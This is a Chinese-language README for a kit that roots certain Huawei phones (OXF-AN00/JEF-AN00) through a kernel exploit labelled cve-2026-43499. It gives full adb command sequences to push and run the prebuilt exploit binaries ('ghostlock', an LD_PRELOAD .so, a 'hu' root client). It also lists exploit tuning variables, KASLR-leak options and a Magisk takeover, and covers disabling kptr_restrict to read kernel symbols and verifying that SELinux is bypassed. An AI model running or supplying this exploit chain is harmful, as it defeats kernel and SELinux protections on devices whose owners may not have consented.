# repro/ — 一键复现（OXF-AN00）

> **JEF-AN00 说明**：本目录的脚本沿用上游 OXF-AN00 流程；
> JEF 的构建、上机与 Magisk live 步骤请优先看 **[../docs/JEF-AN00.md](../docs/JEF-AN00.md)**。
> `repro/bin/` 现在是 JEF-AN00 预编译四件套；`ghostlock` 单文件入口可直接
> 按 `docs/JEF-AN00.md` 使用。QEMU/一键脚本中的 OXF 命名保留作上游参考。

## 多模式脚本 ghostlock.sh

```bash
adb push ghostlock.sh /data/local/tmp/
adb shell chmod 755 /data/local/tmp/ghostlock.sh
adb shell sh /data/local/tmp/ghostlock.sh          # 交互菜单
adb shell sh /data/local/tmp/ghostlock.sh 2        # 直接 Magisk 接管
adb shell sh /data/local/tmp/ghostlock.sh 4        # 启动 Magisk Manager 装的模块
```

| 模式 | 命令 | 状态（本机实测） |
| --- | --- | --- |
| 1 root shell | `sh ghostlock.sh 1` | 进 root shell |
| 2 Magisk 接管 | `sh ghostlock.sh 2` | `31.1:MAGISK:R` + `su -c id` |
| 3 软重启 | `sh ghostlock.sh 3` | 只重启框架（内核不重启），并重跑 post-fs-data → service → boot-complete，已装模块随之生效 |
| 0 状态 | `sh ghostlock.sh 0` | relay / Magisk / 模块 / Zygisk / LSPosed / permissive 一览 |
| 4 启动已安装模块 | `sh ghostlock.sh 4` | Magisk Manager 装的模块生效：执行 post-fs-data/service，Zygisk/LSPosed 启动 |
| check 环境自检 | `sh ghostlock.sh check` | 依赖文件与设备型号检查 |

Windows 用户直接双击 `ghostlock.bat`，支持同样的菜单与 `0/1/2/3/4/check` 参数；
在 Magisk Manager 安装模块后，选 `4) 启动已安装模块` 即可让模块在 live Magisk 下生效
（无需重启，内核/root 中继保持）。

`exptry.bat` 是旧版一键 root 流程的遗留脚本，新入口统一用 `ghostlock.bat`。

为什么没有 KernelSU 与 APatch 的接管模式：KernelSU 3.3.1 与 APatch 11289 的 `late-load` 都只带
**GKI KMI** 的内核模块（`android12-5.10_kernelsu.ko` / `_kernelpatch.ko`），
本机是华为 vendor `5.10.43`，没有 GKI KMI → 命令静默返回 0 但模块不会加载。
因此这两个模式已从 `ghostlock.sh` 移除；exploit 侧仍保留 `KSU_LOAD=1` 的
`load_ko_lio` 钩子，自备设备专用 `.ko` 时可用。

> **重启后建议等约 2 分钟再跑**（实测刚开机 ~25s 就触发会 panic 重启）。
> 脚本不再等待：未稳定时只打印一条警告，随后**立即提权**并输出 ghostlock 二进制
> 的全部日志（`SKIP_WAIT=1` 可关闭这条警告）。手工直接跑 `ghostlock` 时也请注意。


## 最快提取：单文件 ghostlock

```bash
adb push bin/ghostlock /data/local/tmp/
adb shell chmod 755 /data/local/tmp/ghostlock
adb shell /data/local/tmp/ghostlock -c id        # 提权并以 root 执行
adb shell -t /data/local/tmp/ghostlock           # 提权并进交互式 root shell
```

`ghostlock` 是静态 AArch64 二进制，内嵌了 `cve-2026-43499` 的 `.so` 与 `hu`
客户端；它执行的就是下面「没有 bash 的 Windows 环境」里那条手工命令，只是
打包成了一个文件（`.so` / `hu` 会释放到 `/data/local/tmp/.ghostlock/`）。

> **已实测**（2026-12-05，OXF-AN00 / 4.2.0.125）：重启后冷启动
> 22.99 秒、`attempt=1/8` 一次成功；`-c` / `-tt` 交互 / `--status` /
> `--exploit-only` 全部通过。记录见 `docs/实测记录.md` §8。

| 参数 | 作用 |
| --- | --- |
| （无） | 提权后进 root shell（stdin 是 tty 时交互，否则逐行读） |
| `-c 'cmd'` / `-f script` | 提权后以 root 执行一条命令 / 一个脚本 |
| `--exploit-only` | 只提权，不起 shell |
| `--no-exploit` | 中继已在时直接用，不重新打 |
| `--status` | 只检查 root 中继是否在 |
| `--help` / `--version` | — |

## 前置

1. **adb 在 PATH**，或设环境变量 `REPRO_ADB=/path/to/adb`。
2. **设备已开 USB 调试**，USB 连接方式选「传输文件」。
3. 二进制：本仓库 `repro/bin/` 已带**用本包编译好**的四件套
   （`cve-2026-43499` / `cve-exp64` / `hu` / `ghostlock`），可用
   `cd repro/bin && sha256sum -c SHA256SUMS` 核对完整性。要自己编：

   ```bash
   cd ../lion-port && NDK=/path/to/android-ndk bash build_oxf_an00.sh
   # 产物同时落到 ../repro/bin/
   ```

> 上机前建议先离线自检：
> `python ../tools/verify_offsets.py --binary bin/cve-2026-43499`

## 没有 bash 的 Windows 环境（实测走法）

2026-12-05 在一台 OXF-AN00 / 4.2.0.125 上就是用 adb 直接跑的（当时没有 bash）：

```powershell
adb push bin/cve-2026-43499 /data/local/tmp/cve.so
adb shell chmod 755 /data/local/tmp/cve.so

adb shell "LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 \
  SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8 SVC_PERM=1 \
  SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 /system/bin/true"

adb push bin/hu /data/local/tmp/hu
adb shell "chmod 755 /data/local/tmp/hu"
adb shell "/data/local/tmp/hu -c id"          # uid=0(root)

# permissive 真判据
adb shell "/data/local/tmp/hu -c 'mkdir -p /data/local/tmp/mt; mount -t tmpfs none /data/local/tmp/mt && echo MOUNT_OK'"
```

两个实测中会碰到的小点：

1. **`rootsvc: hu deploy ok=0`** —— 中继往 `/dev/.hagisk_dev/hu` 投放失败（本机 `/dev`
   不可建目录）。不影响 root 服务（走 `@wlz_hu_v3` socket），手动 push `hu` 即可。
2. **`su` 首次 `Permission denied`** —— shell（uid 2000）还没授权：

   ```bash
   adb shell "/data/local/tmp/hu -c 'sh /data/local/tmp/grant.sh 2000'"
   ```

   Magisk 安装用 `repro/payload/`（`magisk-43499-device.sh`、`grant.sh`）和
   `repro/magisk-payload/`，或用 `ghostlock.bat`。

## 环境变量

| 变量 | 默认 | 说明 |
| --- | --- | --- |
| `REPRO_ADB` | `adb` | adb 路径 |
| `PERF_LEAK` | `$HERE/bin/perf_leak` | KASLR 采样工具（可选，需自备） |
| `SYMBOLS` | — | `symbols_*.txt`（`perf_leak` 反算 base 用，可选） |
| `GHOSTLOCK_BIN` | `/data/local/tmp/ghostlock` | `ghostlock.sh` 用的单文件入口路径 |
| `MAGISK_DIR` | `/data/local/tmp/magisk-adb` | Magisk payload 目录（`setup.sh` 所在） |
| `SKIP_WAIT` | `0` | 设为 `1` 不打印开机未稳定的警告（仍然直接提权） |
| `QUIET` | `0` | 设为 `1` 时 `ghostlock.sh` 只写日志不打印 |
| `GL_LOG` | `/data/local/tmp/ghostlock.sh.log` | `ghostlock.sh` 日志路径 |

`PERF_LEAK` / `SYMBOLS` 只在 `run_oxf_an00.sh` 的 base 计算分支用到。
若 `cve-2026-43499` 自己能走 tracefs 泄露 KASLR，可以不提供。

## 其它文件用法（文件不完善）

```bash
# 提权 + Magisk（脚本会主动 reboot，约 3-5 分钟）
bash run_oxf_an00.sh 2 --perf

# 只提权，不装 Magisk
bash run_oxf_an00.sh 2 --perf --no-magisk

# 注：--perf 需要自备 perf_leak 与 symbols 文件（PERF_LEAK=... SYMBOLS=...）；
#     不装 Magisk 管理器 APK 不影响 su，需要时把 Magisk-31.1.apk 放到本目录。
```

`run_oxf_an00.sh` 参数：`[轮数] [--perf] [--no-magisk]`（轮数默认 3）。
本 boot 已 root 时直接跑 `ghostlock.sh` 即可，不要重复跑本脚本的提权阶段。

Windows 用户直接双击 `ghostlock.bat`。

## 脚本

| 文件 | 作用 |
| --- | --- |
| `run_oxf_an00.sh` | 主入口：reboot → base 泄露 → 提权 → Magisk → 自检 |
| `run_oxf_an00_ebg.sh` | 上游 EBG 风格（detached 提权 + Zygisk 阶段）。detached 在本机未必稳，仅作参考 |
| `zy0.sh` | 写 magisk setting `zygisk=0`（Magisk 31.1 无内置 Zygisk，需先关掉） |
| `oc_zygisk.sh` | `stop` → `zygiskd` → `start`。**不推荐**，见 `docs/踩坑记录.md`（Zygisk 必须在 post-fs-data 之前起） |
| `ghostlock.bat` | Windows 主入口：与 `ghostlock.sh` 相同的多模式功能（含启动模块） |
| `exptry.bat` | 旧版一键 root 流程（遗留） |
| `00_check.bat` / `10_root.bat` / `soft_reboot.bat` | 辅助脚本 |

## Zygisk / LSPosed

* **Magisk 自带的 Zygisk 可用**：`magisk --sqlite "select * from settings"` 里
  `zygisk=1`（`setup.sh up` 默认写入 1），zygote64 maps 里能看到 `libzygisk` 注入。
* **Zygisk Next / LSPosed 模块也可用**，但模块（`zygisksu` / `zygisk_lsposed`）
  持久化在 `/data/adb/modules/` 后，**必须用本工具提供的软重启 / 模块重载**来加载：
  ```bash
  sh /data/local/tmp/ghostlock.sh 3     # 软重启：stop → post-fs-data → start → service → boot-complete
  sh /data/local/tmp/ghostlock.sh 4     # 启动已安装模块：等价于重跑 setup.sh up
  ```
  不要用手机系统/管理器自带的软重启：在 live Magisk 下它加载模块有 bug
  （见 `docs/踩坑记录.md` 第 16 条）。
* 若改用 Zygisk Next（`zygisksu` 模块），需要关闭 Magisk 内置开关：
  `ZYGISK=0 sh /data/local/tmp/magisk-adb/setup.sh up`（默认 `ZYGISK=1`）。

`magisk --install-module` 装完模块落在 `/data/adb/modules_update/`，
`setup.sh up`（或功能 3/4）后才会迁移到 `/data/adb/modules/`。

## 验证

```bash
adb shell "su -c id"
adb shell "/debug_ramdisk/magisk -v"
adb shell "su -c 'mount -t tmpfs none /data/local/tmp/mt && echo MOUNT_OK'"   # ★ permissive 真判据
adb shell "su -c 'grep -ci zygisk /proc/\$(pidof zygote64)/maps'"            # Zygisk
adb shell "su -c 'ps -A | grep -w lspd'"                                     # LSPosed

# 复核本机偏移是否真的对（root 之后）
adb shell "su -c 'echo 0 > /proc/sys/kernel/kptr_restrict; \
  grep -E \" (_text|selinux_state|ashmem_misc|init_cred)$\" /proc/kallsyms; \
  echo 2 > /proc/sys/kernel/kptr_restrict'"
```

> **不要用 `getenforce` 判断 permissive**：本 build `CONFIG_SECURITY_SELINUX_DEVELOP=n`，
> `getenforce` 恒为 `Enforcing`（设计如此）。只能看「需要 MAC 放行的操作」是否成功。
